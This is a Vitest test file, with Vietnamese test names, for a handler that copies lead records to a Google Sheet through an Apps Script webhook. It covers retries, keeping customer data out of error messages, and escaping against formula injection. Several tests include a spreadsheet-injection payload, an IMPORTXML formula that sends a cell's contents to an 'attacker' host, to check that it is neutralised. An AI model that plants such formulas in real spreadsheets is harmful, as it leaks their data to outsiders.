import { describe, expect, it, vi } from "vitest"

import { createLeadSheetHandler, leadSheetConfigFromEnv, toSheetCell, type LeadSheetDeps, type StoredLead } from "@/lib/lead-sheet"

const lead: StoredLead = {
  id: "0b6f3c1e-8d2a-4f5b-9c7e-1a2b3c4d5e6f",
  name: "Nguyễn Văn An",
  phone: "0382602840",
  source: "Khoá học · Form gọi lại · van-thu",
  receivedAt: new Date("2026-11-14T02:30:00.000Z"),
}
const job = { id: "job-1", topic: "lead.sheet", payload: { leadId: lead.id }, attempts: 1 }

function handler(overrides: Partial<LeadSheetDeps> = {}) {
  const deps: LeadSheetDeps = {
    endpoint: "https://script.example/exec",
    secret: "s3cret",
    loadLead: vi.fn().mockResolvedValue(lead),
    post: vi.fn().mockResolvedValue(true),
    ...overrides,
  }
  return { deps, run: (payload: unknown = job.payload) => createLeadSheetHandler(deps)(payload, job) }
}

describe("createLeadSheetHandler — chép Lead sang Sheet (ADR-0010)", () => {
  it("gửi Lead kèm mã Lead, thời điểm nhận và secret dùng chung", async () => {
    const { deps, run } = handler()
    await run()

    expect(deps.loadLead).toHaveBeenCalledWith(lead.id)
    expect(deps.post).toHaveBeenCalledWith("https://script.example/exec", {
      id: lead.id,
      name: lead.name,
      phone: lead.phone,
      source: lead.source,
      receivedAt: "2026-11-14T02:30:00.000Z",
      secret: "s3cret",
    })
  })

  it("Apps Script không xác nhận hoặc lỗi mạng → ném lỗi để outbox thử lại; thông điệp không có dữ liệu khách", async () => {
    await expect(handler({ post: vi.fn().mockResolvedValue(false) }).run()).rejects.toThrow(/Apps Script không xác nhận/)
    await expect(handler({ post: vi.fn().mockRejectedValue(new Error("Apps Script trả HTTP 500")) }).run()).rejects.toThrow("HTTP 500")

    const error = await handler({ post: vi.fn().mockResolvedValue(false) })
      .run()
      .catch((e: Error) => e.message)
    for (const value of [lead.name, lead.phone]) expect(error).not.toContain(value)
  })

  it("Lead đã bị xoá → xong luôn, không gửi gì", async () => {
    const { deps, run } = handler({ loadLead: vi.fn().mockResolvedValue(null) })
    await run()
    expect(deps.post).not.toHaveBeenCalled()
  })

  it("payload hỏng → lỗi", async () => {
    await expect(handler().run({})).rejects.toThrow(/leadId/)
    await expect(handler().run(null)).rejects.toThrow(/leadId/)
  })
})

describe("chống chèn công thức vào Google Sheet (báo cáo review P0-2)", () => {
  it.each(["=", "+", "-", "@", "\t", "\r"])("giá trị bắt đầu bằng %j được thêm ' ở đầu", (char) => {
    expect(toSheetCell(`${char}IMPORTXML("https://attacker/?"&C2;"//a")`)).toBe(`'${char}IMPORTXML("https://attacker/?"&C2;"//a")`)
  })

  it("giá trị bình thường giữ nguyên; bọc lần hai không đổi gì (Apps Script bọc lại lần nữa)", () => {
    for (const value of ["Nguyễn Văn An", "0382602840", "an@vtn.vn", "", "a=b", " =x", "'=x"]) {
      expect(toSheetCell(value), value).toBe(value)
    }
    expect(toSheetCell(toSheetCell("=1+1"))).toBe("'=1+1")
  })

  it("mọi trường khách gõ được bọc trước khi chép sang Sheet", async () => {
    const evil: StoredLead = {
      ...lead,
      name: '=IMPORTXML("https://attacker/?"&C2;"//a")',
      email: "-a@vtn.vn",
      course: "+Văn thư",
      source: "@nguồn",
      gender: "Nam",
      birthday: "1990-01-01",
    }
    const { deps, run } = handler({ loadLead: vi.fn().mockResolvedValue(evil) })
    await run()

    expect(vi.mocked(deps.post).mock.calls[0][1]).toMatchObject({
      name: `'=IMPORTXML("https://attacker/?"&C2;"//a")`,
      email: "'-a@vtn.vn",
      course: "'+Văn thư",
      source: "'@nguồn",
      phone: "0382602840",
      gender: "Nam",
      birthday: "1990-01-01",
    })
  })
})

describe("leadSheetConfigFromEnv", () => {
  it("cần đủ URL và secret", () => {
    expect(leadSheetConfigFromEnv({ LEAD_SHEET_WEBHOOK_URL: "https://s/exec", LEAD_SHEET_SECRET: "x" })).toEqual({
      endpoint: "https://s/exec",
      secret: "x",
    })
    expect(leadSheetConfigFromEnv({ LEAD_SHEET_WEBHOOK_URL: "https://s/exec" })).toBeNull()
    expect(leadSheetConfigFromEnv({ LEAD_SHEET_WEBHOOK_URL: "https://s/exec", LEAD_SHEET_SECRET: " " })).toBeNull()
    expect(leadSheetConfigFromEnv({})).toBeNull()
  })
})
